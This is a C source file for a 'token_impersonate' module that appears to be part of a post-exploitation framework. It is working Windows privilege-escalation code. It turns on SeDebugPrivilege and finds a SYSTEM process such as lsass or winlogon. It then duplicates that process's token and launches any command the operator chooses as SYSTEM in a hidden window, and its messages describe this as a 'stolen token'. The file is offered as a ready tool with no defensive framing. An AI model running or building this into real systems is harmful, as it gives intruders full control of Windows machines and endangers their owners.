#include "../../module_interface.h"
#include <tlhelp32.h>

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "token_impersonate",
    .description = "Token duplication and impersonation for privilege escalation"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

static BOOL enable_privilege(HANDLE hToken, LPCSTR priv) {
    TOKEN_PRIVILEGES tp;
    LUID luid;
    if (!LookupPrivilegeValueA(NULL, priv, &luid)) return FALSE;
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    return AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
}

// Steal token from a SYSTEM process and spawn a new process with it
static DWORD steal_token(DWORD target_pid, const char* cmd, PBYTE* output, DWORD* output_len) {
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, target_pid);
    if (!hProcess) {
        const char* err = "OpenProcess failed (need SeDebugPrivilege)";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    HANDLE hToken;
    if (!OpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_QUERY, &hToken)) {
        CloseHandle(hProcess);
        const char* err = "OpenProcessToken failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    HANDLE hDupToken;
    if (!DuplicateTokenEx(hToken, MAXIMUM_ALLOWED, NULL,
                          SecurityImpersonation, TokenPrimary, &hDupToken)) {
        CloseHandle(hToken);
        CloseHandle(hProcess);
        const char* err = "DuplicateTokenEx failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    si.lpDesktop = "WinSta0\\Default";

    char cmdline[512];
    strncpy(cmdline, cmd, sizeof(cmdline) - 1);
    cmdline[sizeof(cmdline) - 1] = '\0';   // explicit null (M15)

    if (!CreateProcessAsUserA(hDupToken, NULL, cmdline, NULL, NULL,
                              FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        // Try CreateProcessWithTokenW as fallback
        WCHAR wcmd[512];
        MultiByteToWideChar(CP_ACP, 0, cmdline, -1, wcmd, 512);
        STARTUPINFOW siw = { sizeof(siw) };
        siw.lpDesktop = L"WinSta0\\Default";

        if (!CreateProcessWithTokenW(hDupToken, LOGON_WITH_PROFILE, NULL, wcmd,
                                     CREATE_NO_WINDOW, NULL, NULL, &siw, &pi)) {
            CloseHandle(hDupToken);
            CloseHandle(hToken);
            CloseHandle(hProcess);
            const char* err = "CreateProcess with stolen token failed";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }
    }

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(hDupToken);
    CloseHandle(hToken);
    CloseHandle(hProcess);

    char result[128];
    int len = wsprintfA(result, "spawned PID %lu with stolen token from PID %lu", pi.dwProcessId, target_pid);
    *output_len = len;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, result, *output_len);
    return MOD_SUCCESS;
}

// Enumerate processes to find a SYSTEM token
static DWORD find_system_pid(void) {
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32First(hSnap, &pe)) {
        do {
            // Try well-known SYSTEM processes
            if (_wcsicmp(pe.szExeFile, L"winlogon.exe") == 0 ||
                _wcsicmp(pe.szExeFile, L"lsass.exe")    == 0 ||
                _wcsicmp(pe.szExeFile, L"services.exe") == 0) {
                CloseHandle(hSnap);
                return pe.th32ProcessID;
            }
        } while (Process32Next(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return 0;
}

// Args format: "<pid|auto> <command>"
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err = "usage: <pid|auto> <command>";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Enable SeDebugPrivilege
    HANDLE hSelfToken;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hSelfToken)) {
        enable_privilege(hSelfToken, "SeDebugPrivilege");
        CloseHandle(hSelfToken);
    }

    char input[1024];
    DWORD copy_len = min(args_len, sizeof(input) - 1);
    memcpy(input, args, copy_len);
    input[copy_len] = '\0';

    char* space = strchr(input, ' ');
    if (!space) {
        const char* err = "usage: <pid|auto> <command>";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }
    *space = '\0';
    const char* cmd = space + 1;

    DWORD pid;
    if (_stricmp(input, "auto") == 0) {
        pid = find_system_pid();
        if (pid == 0) {
            const char* err = "could not find SYSTEM process";
            *output_len = (DWORD)strlen(err);
            *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, err, *output_len);
            return MOD_ERROR;
        }
    } else {
        pid = (DWORD)atoi(input);
    }

    return steal_token(pid, cmd, output, output_len);
}
